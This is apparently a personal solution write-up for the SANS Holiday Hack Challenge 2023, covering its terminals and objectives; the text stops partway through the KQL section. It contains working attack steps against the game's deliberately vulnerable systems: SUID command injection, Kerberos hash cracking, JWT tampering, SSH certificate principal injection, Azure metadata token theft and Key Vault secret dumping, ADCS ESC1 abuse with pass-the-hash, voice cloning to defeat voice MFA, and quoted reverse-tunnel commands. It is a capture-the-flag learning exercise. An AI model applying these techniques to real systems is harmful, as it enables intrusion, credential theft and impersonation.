# Holiday Hack 2023, 6 Geese A-Lei-ing.

I used this writeup as a script to have AI generate a video of it, you can view it [AI Created Video](https://www.youtube.com/watch?v=MgYMmYP3ARU).  It is terribly bad and I am sorry you are watching it.

## Orientation
Talk to Jingle Ringford for your introduction, after accessing the terminal for a quick lesson on how to use them and do not forget the fishing pole before you leave.
To complete the terminal type `answer`.
 
![image](https://github.com/legacyboy/HH2023/assets/41591561/588b8ad3-c90e-44a8-88d9-617fc0e9d577)

 
![image](https://github.com/legacyboy/HH2023/assets/41591561/851c685e-e5d7-4039-b763-f1894c5cb7b2)

 
![image](https://github.com/legacyboy/HH2023/assets/41591561/6feb7803-9cdf-483e-a731-8c95a7daae74)

Once you have completed these you can set sail and hit the water. Leaving port if you head East, you will find Frosty’s Beach.

## Snowball Hero
Your first visit on Frosty’s Beach is Santa for an introduction and he will direct you to a snowball fight with Morcel Nougat.

![image](https://github.com/legacyboy/HH2023/assets/41591561/2061dbee-fb5e-42cb-88f1-8199884dab9c)

For initial inspection you can open the game in a new tab (Firefox), this will help to examine it.
There are a few variables we can use to alter the game in our favor from the console.

`player.health` can be altered to increase the amount of damage we can take.

`snowballDmg` if set to 0 will stop the opponents from damaging you, this will also give you more time to mess around.

To play in single player mode we need to enable it. Get the frames current source, you can do this by opening the frame in a new tab.  Winning in this tab will not get the achievement, we need to do it in the iframe.

    https://hhc23-snowball.holidayhackchallenge.com/room/?username=XXXX&roomId=XXXX&roomType=private&gameType=co-op&id=XXXX&dna=XXXXX&singlePlayer=false

We need `singlePlayer=true`.
Inspect the site with the developer tools, in chrome we need to get the frames location.

`window.location.href`

Copy what is returned, then set a new window.location.href.  With = and make sure to use “” and set singlePlayer=true.

![image](https://github.com/legacyboy/HH2023/assets/41591561/b1ca8380-b999-4a00-84d7-0bd8024ea339)

Let elf the dwarf do all the work.

Done.

![image](https://github.com/legacyboy/HH2023/assets/41591561/8bda9d19-8a49-4f53-a4d0-c802758ed2a8)

## Linux 101
Type yes to begin.

    Yes

List home dir

    ls

Now find the troll in the troll.

    cat troll

Now remove the troll in your home directory.

    rm troll

Print the present working directory using a command.

    pwd

Good job but it looks like another troll hid itself in your home directory. Find the hidden troll!

    ls -alh

Excellent, now find the troll in your command history.

    cat .bash_history

Find the troll in your environment variables.

    env

Next, head into the workshop

    cd workshop/

A troll is hiding in one of the workshop toolboxes. Use "grep" while ignoring case to find which toolbox the troll is in.

    cat *.txt | grep -i troll

A troll is blocking the present_engine from starting. Run the present_engine binary to retrieve this troll.

    chmod +x present_engine
    ./present_engine 

Trolls have blown the fuses in /home/elf/workshop/electrical. cd into electrical and rename blown_fuse0 to fuse0.

    cd electrical/
    mv blow_fuse0 fuse0

Now, make a symbolic link (symlink) named fuse1 that points to fuse0

    ln -s fuse0 fuse1

Make a copy of fuse1 named fuse2.

    cp fuse1 fuse2

We need to make sure trolls don't come back. Add the characters "TROLL_REPELLENT" into the file fuse2.

    echo "TROLL_REPELLENT" > fuse2

Find the troll somewhere in /opt/troll_den.

    cd /opt/troll_den
    find . -type f | grep -i troll
      ./apps/showcase/src/main/resources/tRoLl.6253159819943018
    cd /opt/apps/showcase/src/main/resources/
    ls

Find the file somewhere in /opt/troll_den that is owned by the user troll.

    find /opt/troll_den -type f -exec ls -alh {} \; | grep -i troll | grep -iv root

Find the file created by trolls that is greater than 108 kilobytes and less than 110 kilobytes located somewhere in /opt/troll_den.

    find /opt/troll_den -type f -exec ls -alh {} \; | grep 109

List running processes to find another troll.

    ps -aux

The 14516_troll process is listening on a TCP port. Use a command to have the only listening port display to the screen.

    netstat -an

The service listening on port 54321 is an HTTP server. Interact with this server to retrieve the last troll.

    curl localhost:54321;echo

Your final task is to stop the 14516_troll process to collect the remaining presents.

    netstat -nlp
      Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name 
      tcp        0      0 0.0.0.0:54321           0.0.0.0:*               LISTEN      13792/python3
    kill -9 13792

Congratulations, you caught all the trolls and retrieved all the presents!
Type "exit" to close...

    Exit

![image](https://github.com/legacyboy/HH2023/assets/41591561/210e974b-03ad-4d85-861d-de8f359a5452)


## Reportinator

There are 9 items in the report that can either be true or false.  
You could read the entire report and try to select the AI hallucinations, which I did, and I was not successful at.  
Or as a backup plan you could use the inspector and some curl and try all 512 combinations of 9 bits. Which is way faster.  
If you want to do even less work, you could ask chatgtp to do all of the thinking for you too.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/3cab94e8-8db9-4d67-b36a-457f7b0a6caa)

I did the process in perl.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/87dd836a-40ed-4103-b594-d39a8f044413)

The correct answer is.  
`input-1=0&input-2=0&input-3=1&input-4=0&input-5=0&input-6=1&input-7=0&input-8=0&input-9=1`

![image](https://github.com/legacyboy/HH2023/assets/41591561/0faed18d-10fa-4bf9-8e8b-78456876405f)

## Azure 101

This is an excellent exercise for chatgtp to do.  Just ask for directions and it will return what you need.  

You may not know this but the Azure cli help messages are very easy to access. First, try typing: az help | less  
 
    az help | less  
Next, you've already been configured with credentials. Use 'az' and your 'account' to 'show' your current details and make sure to pipe to less ( | less )

    az accout show
Excellent! Now get a list of resource groups in Azure.

    az group list
Ok, now use one of the resource groups to get a list of function apps.

    az functionapp list --resource-group northpole-rg1 --output table
Find a way to list the only VM in one of the resource groups you have access to.

    az vm list --resource-group northpole-rg2 --output table
Find a way to invoke a run-command against the only Virtual Machine (VM) so you can RunShellScript and get a directory listing to reveal a file on the Azure VM.

    az vm run-command invoke --resource-group northpole-rg2 --name NP-VM1 --command-id RunShellScript --scripts "ls -l /"

![image](https://github.com/legacyboy/HH2023/assets/41591561/9dd3d54f-a1ed-4a4c-9539-6be518321c6a)

## Linux PrivEsc
The target of this attack is going to be simplecopy.  
Since it runs as a specific user and not as the user running it we can do some command injection to get what we need.  

    find / -perm -u=s -type f 2>/dev/null 
    elf@4daececfe8fe:/$ ls -alh /usr/bin/simplecopy 
    -rwsr-xr-x 1 root root 17K Dec  2 22:17 /usr/bin/simplecopy
    touch 1
    /usr/bin/simplecopy 1 "test;/bin/bash"
    cat /etc/runtoanswer.YAML
    # The answer that the user is expected to enter - case sensitive
    # (This is optional - if you don't have an answer, then running this will immediately win)
    answer: "santa"
    root@d21054529526:/# cd root
    root@d21054529526:/root# ls
    runmetoanswer
    root@d21054529526:/root# ./runmetoanswer 
    Who delivers Christmas presents?

    > santa
    Your answer: santa

    Checking....
    Your answer is correct!

## Hashcat
    hashcat -a 0 -m 18200 -w 1 -u 1 --kernel-accel 1 --kernel-loops 1  hash.txt password_list.txt –force
    Approaching final keyspace - workload adjusted.  
    [$krb5asrep$23$alabaster_snowball@XMAS.LOCAL:22865a2bceeaa73227ea4021879eda02$8f07417379e610e2dcb0621462fec3675bb5a850aba31837d541e50c622dc5faee60e48e019256e466d29b4d8c43cbf5bf7264b12c21737499cfcb73d95a903005a6ab6d9689ddd2772b908fc0d0aef43bb34db66af1dddb55b64937d3c7d7e93a91a7f303fef96e17d7f5479bae25c0183e74822ac652e92a56d0251bb5d975c2f2b63f4458526824f2c3dc1f1fcbacb2f6e52022ba6e6b401660b43b5070409cac0cc6223a2bf1b4b415574d7132f2607e12075f7cd2f8674c33e40d8ed55628f1c3eb08dbb8845b0f3bae708784c805b9a3f4b78ddf6830ad0e9eafb07980d7f2e270d8dd1966:IluvC4ndyC4nes](mailto:$krb5asrep$23$alabaster_snowball@XMAS.LOCAL:22865a2bceeaa73227ea4021879eda02$8f07417379e610e2dcb0621462fec3675bb5a850aba31837d541e50c622dc5faee60e48e019256e466d29b4d8c43cbf5bf7264b12c21737499cfcb73d95a903005a6ab6d9689ddd2772b908fc0d0aef43bb34db66af1dddb55b64937d3c7d7e93a91a7f303fef96e17d7f5479bae25c0183e74822ac652e92a56d0251bb5d975c2f2b63f4458526824f2c3dc1f1fcbacb2f6e52022ba6e6b401660b43b5070409cac0cc6223a2bf1b4b415574d7132f2607e12075f7cd2f8674c33e40d8ed55628f1c3eb08dbb8845b0f3bae708784c805b9a3f4b78ddf6830ad0e9eafb07980d7f2e270d8dd1966:IluvC4ndyC4nes)!
    runtoanswer 
    What is the password for the hash in /home/elf/hash.txt ?

    > IluvC4ndyC4nes!
    Your answer: IluvC4ndyC4nes!

    Checking....
    Your answer is correct!


## ElfHunt

The hint talks about cookies, the cookie for the game is a JWT, the values in it are just base64 encoded.  
Start the game and inspect the cookie, copy the value out for elfhunt.org.  
Decode the value, we only need what is after the “.”.  
You will see that its value is {"speed":-500}, take a zero off {"speed":-50} then put it back to base64 and rebuild the cookie and then start the game again.  It will be much slower now.   

    eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzcGVlZCI6LTUwMH0

To:

    eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzcGVlZCI6LTUwLCJ3Ijp0cnVlfQ

Take note of the information provided in the journal entry.

![image](https://github.com/legacyboy/HH2023/assets/41591561/4987c71e-bbac-4b9f-be80-630d2fc03192)

## Certificate SSHenanigans

This is a little more challenging than the previous objectives. We know we must do the following.  

1. Use the monitor account to gain access to the server at ssh-server-vm.santaworkshopgeeseislands.org.
2. The server uses ssh certificates to control access and we have been giving a site to generate our own certificate.
3. Then somehow, we need to gain access to Alabaster’s TODO list.

Start with just gaining access to the ‘monitor’ account, generate a keypair.  Then take your public key and get it signed from the API site.  

    ssh-keygen -C 'monitor' -f monitor_ssh_key

Take monitor_ssh_key.pub, and copy it to the site. 
    https://northpole-ssh-certs-fa.azurewebsites.net/api/create-cert?code=candy-cane-twirl

We need it signed. Then the server will return our signed monitor key.

![image](https://github.com/legacyboy/HH2023/assets/41591561/49d03be3-5a8f-4550-8250-0dc3e229da8e)

Remember this coming in JSON we ONLY need the value of ssh_cert:, the rest you can leave out.  
Copy its contents to your .ssh/id_rsa.pub, you are also going to need to rename monitor_ssh_key to id_rsa can place it in the same directory. Then you can ssh in.  

    ssh monitor@ssh-server-vm.santaworkshopgeeseislands.org

Next escape from the application, a simple ctrl-c will do it. We are now on the server as monitor.  
Check /etc/ssh/auth_principals/, if you check monitor it has elf.  When we got our public key signed it listed the principal as elf so that is what is connecting the accounts.  If you look in alabaster it’s admin, so we need to get our principal to be ‘admin’. If we could see the source of application that does the signing, we might have an easier time. Keep this session open, we are going to need it to run the commands.  
Let’s get a token and we can start messing around.  We are aiming to accomplish item 4 from the pentest report.  

    curl 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https%3A%2F%2Fmanagement.azure.com%2F' -H Metadata:true -s

Again, the response is JSON, we just needed the value of access_token.  There is additional information in the token that we are going to need. We need resourcegroups and subscriptions. It is JWT so base64 its contents and find them.  

    "xms_mirid":"/subscriptions/2b0942f3-9bca-484b-a508-abdae2db5e64/resourcegroups/northpole-rg1/providers/Microsoft.ManagedIdentity/userAssignedIdentities/northpole-ssh-server-identity"

We want access to the source code for the app, one more step with that information.

    curl -X GET \
    'https://management.azure.com/subscriptions/2b0942f3-9bca-484b-a508-abdae2db5e64/resourceGroups/northpole-rg1/providers/Microsoft.Web/sites/northpole-ssh-certs-fa/sourcecontrols/web?api-version=2022-03-01' \
    -H ‘Authorization: Bearer TOKEN’

Ta-da!

`{"repoUrl":https://github.com/SantaWorkshopGeeseIslandsDevOps/northpole-ssh-certs-fa`

The parameter we need to alter is `principal`, I guess we could have guessed that. Lets make a new key for alabaster and have it signed with some santa magic.  

    ssh-keygen -C 'alabaster' -f alabaster_ssh_key

Just like before take alabaster_ssh_key.pub and get it signed. But we are going to use BURP to inject some additional information.  We want the parameter to be in the POST information and add in a new value for principal.  Make sure to include a “,” after your new entry.  

    {
      "principal": "admin",
      "ssh_pub_key":"KEY”
    }

We will get a response back now with our new signed alabaster (admin) key!  

    {
        "ssh_cert": "rsa-sha2-512-cert-v01@openssh.com 
    AAAAIXJzYS1zaGEyLTUxMi1jZXJ0LXYwMUBvcGVuc3NoLmNvbQAAACY2Nzc2NzI5NTg2N

Set it up just like the previous key, in .ssh with the pub version next to it named correctly. Be mindful of the permissions.  

    ssh alabaster@ssh-server-vm.santaworkshopgeeseislands.org
    cat alabaster_todo.md
    # Geese Islands IT & Security Todo List

    - [X] Sleigh GPS Upgrade: Integrate the new "Island Hopper" module into Santa's sleigh GPS. Ensure Rudolph's red nose doesn't interfere with the signal.
    - [X] Reindeer Wi-Fi Antlers: Test out the new Wi-Fi boosting antler extensions on Dasher and Dancer. Perfect for those beach-side internet browsing sessions.
    - [ ] Palm Tree Server Cooling: Make use of the island's natural shade. Relocate servers under palm trees for optimal cooling. Remember to watch out for falling coconuts!
    - [ ] Eggnog Firewall: Upgrade the North Pole's firewall to the new EggnogOS version. Ensure it blocks any Grinch-related cyber threats effectively.
    - [ ] Gingerbread Cookie Cache: Implement a gingerbread cookie caching mechanism to speed up data retrieval times. Don't let Santa eat the cache!
    - [ ] Toy Workshop VPN: Establish a secure VPN tunnel back to the main toy workshop so the elves can securely access to the toy blueprints.
    - [ ] Festive 2FA: Roll out the new two-factor authentication system where the second factor is singing a Christmas carol. Jingle Bells is said to be the most secure.

Alabaster is making ‘Gingerbread’.


## Active Directory

The ssh access gained from Alabasters account is needed to complete this objective.  We need to gain access to the secret file on the fileshare. We need to keep using our token we got from before.  We are looking for some credentials so maybe we should look for a keyvault and we are also going to need something to connect to with those credentials.  

    curl -X GET \
    -H "Authorization: Bearer TOKEN" \
    -H "Content-Type: application/json" \
    "https://management.azure.com/subscriptions/2b0942f3-9bca-484b-a508-abdae2db5e64/resourceGroups/northpole-rg1/providers/Microsoft.KeyVault/vaults?api-version=2019-09-01"


The token we have will tell us about the vault, but it will not give us access to it.

    {"error":{"code":"Unauthorized","message":"AKV10022: Invalid audience. Expected https://vault.azure.net, found: [https://management.azure.com/."}](https://management.azure.com/.%22%7d)}

We need a vault token.

    curl 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://northpole-it-kv.vault.azure.net/'  -H Metadata:true -s

Then we can list the secrets in the vault.

    curl -X GET \
      -H "Authorization: Bearer TOKEN" \
      "https://northpole-it-kv.vault.azure.net/secrets?api-version=7.2"

    "value":[{"id":"https://northpole-it-kv.vault.azure.net/secrets/tmpAddUserScript","attributes": 
    {"enabled":true,"created":1699564823,"updated":1699564823,"recoveryLevel":"Recoverable+Purgeable","recoverableDays":90},"tags":{}}],"nextLink":null}

Then use the vault key again and see what is in it.

    curl -X GET \
      -H "Authorization: Bearer TOKEN " \
      "https://northpole-it-kv.vault.azure.net/secrets/tmpAddUserScript?api-version=7.2"


    {"value":"Import-Module ActiveDirectory; $UserName = \"elfy\"; $UserDomain = \"northpole.local\"; $UserUPN = \"$UserName@$UserDomain\"; $Password = 
    ConvertTo-SecureString \"J4`ufC49/J4766\" -AsPlainText -Force; $DCIP = \"10.0.0.53\"; New-ADUser -UserPrincipalName $UserUPN -Name $UserName - 
    GivenName $UserName -Surname \"\" -Enabled $true -AccountPassword $Password -Server $DCIP -PassThru","id":"https://northpole-it- 
    kv.vault.azure.net/secrets/tmpAddUserScript/ec4db66008024699b19df44f5272248d","attributes": 
    {"enabled":true,"created":1699564823,"updated":1699564823,"recoveryLevel":"Recoverable+Purgeable","recoverableDays":90},"tags":{}}


There is the username, password, and target.  
Username = elfy  
Password = J4`ufC49/J4766  
Target = 10.0.0.53  

Now use the smbclient.py script in impacket, note the ` has been escaped in the password.  

    ./smbclient.py northpole.local/elfy:J4\`ufC49/J4766@10.0.0.53
    # shares
    ADMIN$
    C$
    D$
    FileShare
    IPC$
    NETLOGON
    SYSVOL
    
    use FileShare
    # use FileShare
    # dir
    *** Unknown syntax: dir
    # ls
    drw-rw-rw-          0  Thu Dec 14 01:43:34 2023 .
    drw-rw-rw-          0  Thu Dec 14 01:43:30 2023 ..
    -rw-rw-rw-     701028  Thu Dec 14 01:43:33 2023 Cookies.pdf
    -rw-rw-rw-    1521650  Thu Dec 14 01:43:33 2023 Cookies_Recipe.pdf
    -rw-rw-rw-      54096  Thu Dec 14 01:43:34 2023 SignatureCookies.pdf
    drw-rw-rw-          0  Thu Dec 14 01:43:34 2023 super_secret_research
    -rw-rw-rw-        165  Thu Dec 14 01:43:34 2023 todo.txt
    # cat todo.txt
    1. Bake some cookies.
    2. Restrict access to C:\FileShare\super_secret_research to only researchers so everyone cant see the folder or read its contents
    3. Profit
    cd super_secret_research
    [-] SMB SessionError: STATUS_ACCESS_DENIED({Access Denied} A process has requested access to an object but has not been granted those access rights.)


We can see the folder we want access to now, but it looks like we need to change our access level.  But we now have a foothold in the domain and can start looking for more information.  

    ./net.py northpole.local/elfy:J4\`ufC49/J4766@10.0.0.53 user
    Impacket v0.11.0 - Copyright 2023 Fortra
    
    [*] Enumerating users ..
      1. alabaster
      2. Guest
      3. krbtgt
      4. elfy
      5. wombleycube

Wombleycube looks like a great user to be.  From the Reportinator challenge, the first listing seems like it might help.  We want to be someone else, and there just happens to be certipy in the impacket directory.


    ./certipy find -vulnerable -target-ip 10.0.0.53 -u elfy@10.0.0.53 -p J4\`ufC49/J4766
    Template Name : NorthPoleUsers
    [!] Vulnerabilities
    ESC1 : 'NORTHPOLE.LOCAL\\Domain Users' can enroll, enrollee supplies subject and template allows client authentication

That is what we want to do right there.

    alabaster@ssh-server-vm:~/impacket$ certipy req -username elfy@northpole.local -password J4\`ufC49/J4766 -ca northpole-npdc01-CA -target 10.0.0.53 - 
    template NorthPoleUsers -upn wombleycube@northpole.local -dns 10.0.0.53
    [*] Saved certificate and private key to 'wombleycube_10.pfx'
    
    alabaster@ssh-server-vm:~/impacket$ certipy auth -pfx wombleycube_10.pfx -dc-ip 10.0.0.53
    Certipy v4.8.2 - by Oliver Lyak (ly4k)
    
    [*] Found multiple identifications in certificate
    [*] Please select one:
        [0] UPN: 'wombleycube@northpole.local'
        [1] DNS Host Name: '10.0.0.53'
    > 0
    [*] Using principal: wombleycube@northpole.local
    [*] Trying to get TGT...
    [*] Got TGT
    [*] Saved credential cache to 'wombleycube.ccache'
    [*] Trying to retrieve NT hash for 'wombleycube'
    [*] Got hash for 'wombleycube@northpole.local': aad3b435b51404eeaad3b435b51404ee:5740373231597863662f6d50484d3e23


We just have the hash, but that is going to be enough.  We can just authenticate with that!

    ./smbclient.py -hashes aad3b435b51404eeaad3b435b51404ee:5740373231597863662f6d50484d3e23 northpole.local/wombleycube@10.0.0.53
    Impacket v0.11.0 - Copyright 2023 Fortra
    
    Type help for list of commands
    # shares
    ADMIN$
    C$
    D$
    FileShare
    IPC$
    NETLOGON
    SYSVOL
    # use FileShare
    # ls
    drw-rw-rw-          0  Sat Dec 30 01:15:19 2023 .
    drw-rw-rw-          0  Sat Dec 30 01:15:15 2023 ..
    -rw-rw-rw-     701028  Sat Dec 30 01:15:19 2023 Cookies.pdf
    -rw-rw-rw-    1521650  Sat Dec 30 01:15:19 2023 Cookies_Recipe.pdf
    -rw-rw-rw-      54096  Sat Dec 30 01:15:19 2023 SignatureCookies.pdf
    drw-rw-rw-          0  Sat Dec 30 01:15:19 2023 super_secret_research
    -rw-rw-rw-        165  Sat Dec 30 01:15:19 2023 todo.txt
    # cd super_secret_research
    # ls
    drw-rw-rw-          0  Sat Dec 30 01:15:19 2023 .
    drw-rw-rw-          0  Sat Dec 30 01:15:19 2023 ..
    -rw-rw-rw-        231  Sat Dec 30 01:15:19 2023 InstructionsForEnteringSatelliteGroundStation.txt
    # cat InstructionsForEnteringSatelliteGroundStation.txt
    Note to self:
    
    To enter the Satellite Ground Station (SGS), say the following into the speaker:
    
    And he whispered, 'Now I shall be out of sight;
    So through the valley and over the height.'
    And he'll silently take his way.
    
There we have the name of the file.  
`InstructionsForEnteringSatelliteGroundStation.txt`  
We also have instructions for entering the Satellite Ground Station.  


## Space Island Door Access Speaker

If we head to Space Island and Spaceport Point, Jewel Loggins is standing beside a door that we are going to want to get through.  The door is protected by voice-based MFA, and since we just completed the AD challenge, we even know what to say.  Jewel will send you to go find Wombley to get his voice.  He is currently on Film Noir Island in Chiaroscuro city.  Also, we are going to need some sort of tool to use his voice to say what we need.  

Thankfully Wombley is working on a fantastic audio book!  
That is exactly what we need to get our passcode.  

    https://play.ht/

Just need to upload the wav of the audio book. Make sure to use the entire phrase as the passcode.  With our wav passcode in hand, we can head back to the spaceport and gain access to the door.  


## Camera Access

After walking to the right, you will find the entry to the satellite control station with Wombley inside.  
We need the software to gain entry to the satellite, the vending machine in the room will dispense a sample.  The sample is a zip file with a docker container inside that we need to run.  

Inside the zip file is the build_and_run.sh script and a README.md.  The README contains instructions on the SUPERVISOR directory that Wombley said we would never find, see it pays to read the readme.  
It also has instructions to get wireguard setup.  
Once you get the container running, we need to connect to the system, there is a VNC server listening on localhost:5900.  Next click on the centre console (in the game) and then the gator in the bottom right side. Click the ‘time travel’ button.  This will build our system to connect to and provide the configuration for wireguard.  

In the docker copy the client information to /etc/wireguard/wg0.conf, then wg-quick up wg0 to bring up the connection.  

We can then start the satellite client; we have the connection string from the readme file. Enter it and then click “Fetch information”.  

    maltcp://10.1.1.1:1024/nanosat-mo-supervisor-Directory

I completed this by selecting the Service name “Action” and clicking “Connect to Selected Provider”.  
You should then have a tab of “Apps Launcher service”.  There will be two listed, missile-targeting-system and camera.  We will come back to the first in the next challenge, but for this we need access to the camera.  Click on it and select “runApp”.  

We will get a new service directory to connect to.  

    maltcp://10.1.1.1:1025/camera-Directory

Repeat the previous steps, put it in Directory Service URI and click “Fetch Information”.  
Click service name “Action” again and “Connect to Selected Provider”.  
Go to the Action service tab. We are going to need to get the camera to take a picture so we ca nab it.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/c418aaa6-891a-465c-836b-570a6c4ed438)

Select the only entry and click “submitAction”.  
Now got to the “Parameter service” tab.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/ff363951-d40e-4a29-b193-3b554c8ae161)

Select “Base64SnapImage” and “getValue”, then we get a long string that is going to be very difficult to copy since you cannot select it.  Good news, maltcp is not encrypted.  We are going to use tcpdump and wireshare to recover the string from the traffic.  The first time I ran the container I was not able to run either of those tools. I had to alter build_and_run.sh, there is two lines in there. I just commented one and uncommented the other and I had the ability to run tcpdump.  

The camera service runs on port 1025, so let’s just get that traffic.  All we need to capture is the return of “getValue” so just have the button ready once you start capturing traffic.  

    tcpdump -i wg0 -s0 -w dump.pcap port 1025

    wireshark dump.pcap

Our conversation should be the only one in there.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/dbe5bd5e-c9b6-41dd-b2eb-19f780b5d1ec)

Right click the stream and select Follow > TCP Stream, it will take some time for the entire stream to process so go get a beer.  
To see where to start copying from the dump, run “getValue” again.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/b9f3668e-0946-4cbe-8d0a-edce1c0657d5)

It is base64, it will end like most base64 ==.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/251f0f79-11a9-4249-84ea-c37c486cbb90)

Copy the text to a file in the VNC environment, then base64 -d the contents to a new file.  
Then open it.  

    $cat out | base64 -d > image.jpg
    $open image.jpg

![image](https://github.com/legacyboy/HH2023/assets/41591561/e9c484ec-7494-4f9f-94d4-7ecee36a4a8e)

There is item 3 on Jacks list, do not forget the “!” when you enter the answer.  


## Missile Diversion

We have one last challenge to complete the story line.  We now need to re-aim Jacks missiles to the sun and away from Santa.  Remember the missile-targeting-system that was next to the Camera we started? That is what we need to go after. Running it will start a new system.  

    maltcp://10.1.1.1:1026/missile-targeting-system-Directory

![image](https://github.com/legacyboy/HH2023/assets/41591561/7fde49d8-4d1e-4bc1-a668-0e4ae46d31d3)

Go to “Action” again, and “Action service”.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/bbefff24-3143-441f-a373-d05a5656c99e)

We have a Debug action, this is good. Click “submitAction” and you can see the result in “Parameter service”  

![image](https://github.com/legacyboy/HH2023/assets/41591561/8175a373-19e1-4025-a648-e6877b81024c)

That looks like we are doing some sort of SQL query on the server, we can try to utilize the Debug as a vector for an SQLi.  But I am lazy, we have the source code for the container on our system.  That code should contain the connection information to the database, who wants to do SQLi when you can just login!  

We will need a tool that can decompile Java. I used JD-gui.  If you review missile-targeting-system-2.1.0-SNAPSHOT.jar it contains two files.  The larger of the two, MissileTargetingSystemMCAdapter.class has an interesting string in it.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/931184f4-f1f1-495f-9c3f-c5df3d405c19)


There is our username and password for access to the database.  
Now we just need to connect to the system, the docker container we have does not have any of the tools that we are going to need. But GateXOR was kind enough to give use a wireguard configuration file, just use that.  
Install wiregaurd on your system of choice and do the same procedure as before.   

    wg-quick up wg0

We are connected now; we should be able to login.  Obviously, the SQL server is not running on our system, otherwise we would not need to connect to wireguard. Let’s try to connect to 10.1.1.1 and see if our SQL server is running there.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/74a16ec3-6e27-402e-afc8-288648970aef)

Gravy. Look around and see what we what access to.

![image](https://github.com/legacyboy/HH2023/assets/41591561/5892f9c3-12b1-4e37-a6e8-d93dd46709fa)

We only have access to INSERT to satellite_query.  That is disappointing.  If not, we could just run an UPDATE on pointing_mode, sad face.  
Let’s see what is in satellite_query.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/95396d05-3fc8-4f5a-9b5f-36e2ebe9b935)
![image](https://github.com/legacyboy/HH2023/assets/41591561/5c0048f6-e7ed-4387-8136-6864017e8bbe)
![image](https://github.com/legacyboy/HH2023/assets/41591561/0c257101-4324-4445-9a8b-f97b39fe5dee)


I have no idea what is in object, but it looks like some sort of blob being stored in the database.  
The result looks very nice, I am not going to read that. I am going to ask ChatGTP what it does.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/c627c5e9-cd8f-435f-98a7-1f3613cbdb27)

ChatGTP says this code can either work with a filepath or an SQL statement. Now we are talking.  From what I can see from the database, it will run what is in “object” then display the output to “results”.  

If we are going to be storing Java inside a tuple of a database it must be serialized, we already have our solution to finish the game in front of us.  We just need to reserialize it and put it back.  

I have no idea how-to serialize Java, so I just asked ChatGTP to show me how.  But this code requires arguments to serialize properly. For serialization to take place we are going to need the .class file, we cannot do it with the .java code itself.  ChatGTP can provide instructions on how to compile the code to .class. You will need to install ‘javac’. Save the example script to SatelliteQueryFileFolderUtility.java, be fastidious about the names, java will not like it if they are off.  We also want to use the same name as the one that is already in the DB.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/a2ef2d2b-859e-4fe7-89fb-4de6fb8123e5)

After the first failure, I sent the errors to ChatGTP and got our winner back. I just needed to make my own SQL command.

![image](https://github.com/legacyboy/HH2023/assets/41591561/e20fcf57-8dc9-40d2-ad97-6006f0fc2dd3)

![image](https://github.com/legacyboy/HH2023/assets/41591561/0b6990e8-3db1-4ed9-a248-a5b19ca7b39e)

We now need to serialize the Java so we can insert it back into the DB.  This script will output our Java to the .ser file, we then need to convert it to HEX and then insert it.   

XXD is the tool for that, before the insertion we just need a long string, so remove the new lines from the hex file.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/3f44889c-9ac0-4b1a-8289-053cffc6b7af)
![image](https://github.com/legacyboy/HH2023/assets/41591561/35b91613-0d88-433b-918d-7129e109d8a7)

As soon as you run the INSERT you will get the victory message.  

![image](https://github.com/legacyboy/HH2023/assets/41591561/2625e96f-bbf1-4890-8f88-e6915573ebf1)
![image](https://github.com/legacyboy/HH2023/assets/41591561/89af5213-1cf8-46eb-8fb2-1ad0cf36ab85)

## Na'an

This requires no magic. Just keep playing hands with the value of 0,1,8,9,nan and you will win.

![image](https://github.com/legacyboy/HH2023/assets/41591561/d8a607d5-e361-469d-a299-a8bb50024651)

![image](https://github.com/legacyboy/HH2023/assets/41591561/58951750-8806-4c38-8426-6ac846a69a55)


## KQL Kraken Hunt

We will use the Kusto explorer to answer these questions.  
### Onboarding
How many Craftperson Elf's are working from laptops?  
`25`

    Employees | where hostname contains "-Laptop" | where role contains "Craftsperson" | summarize UniqueCount = dcount(hostname)

### Case 1
What is the email address of the employee who received this phishing email?

    Email | where link contains "Food.docx"
    [alabaster_snowball@santaworkshopgeeseislands.org](mailto:alabaster_snowball@santaworkshopgeeseislands.org)

What is the email address that was used to send this spear phishing email?

    cwombley@gmail.com

What was the subject line used in the spear phishing email?

    [EXTERNAL] Invoice foir reindeer food past due

### Case 2

    Employees | where email_addr contains "alabaster"

What is the role of our victim in the organization?  

`Head Elf`  

What is the hostname of the victim's machine?  

`Y1US-DESKTOP`  

What is the source IP linked to the victim?  

`10.10.0.4`  

### Case 3

What time did Alabaster click on the malicious link? Make sure to copy the exact timestamp from the logs!  

    OutboundNetworkEvents | where src_ip == "10.10.0.4"
    2023-12-02 10:12:42.0000000
What file is dropped to Alabaster's machine shortly after he downloads the malicious file?  

    FileCreationEvents | where hostname == "Y1US-DESKTOP" | where timestamp >= datetime(2023-12-02 10:12:42.0000000)
    C:\ProgramData\Windows\Jolly\giftwrap.exe
    4c199019661ef7ef79023e2c960617ec9a2f275ad578b1b1a027adb201c165f3

`giftwrap.exe`

### Case 4

The attacker created a reverse tunnel connection with the compromised machine. What IP was the connection forwarded to?

    ProcessEvents | where hostname == "Y1US-DESKTOP" | where process_commandline contains "3389"

`"ligolo" --bind 0.0.0.0:1251 --forward 127.0.0.1:3389 --to 113.37.9.17:22 --username rednose --password falalalala --no-antispoof`



What is the timestamp when the attackers enumerated network shares on the machine?

    ProcessEvents | where hostname == "Y1US-DESKTOP" | where process_commandline contains "net share"
`2023-12-02 16:51:44.0000000`

What was the hostname of the system the attacker moved laterally to?

    ProcessEvents | where hostname == "Y1US-DESKTOP" | where process_commandline contains "net use"

`cmd.exe /C net use \\NorthPolefileshare\c$ /user:admin AdminPass123`

### Case 5

When was the attacker's first base64 encoded PowerShell command executed on Alabaster's machine?

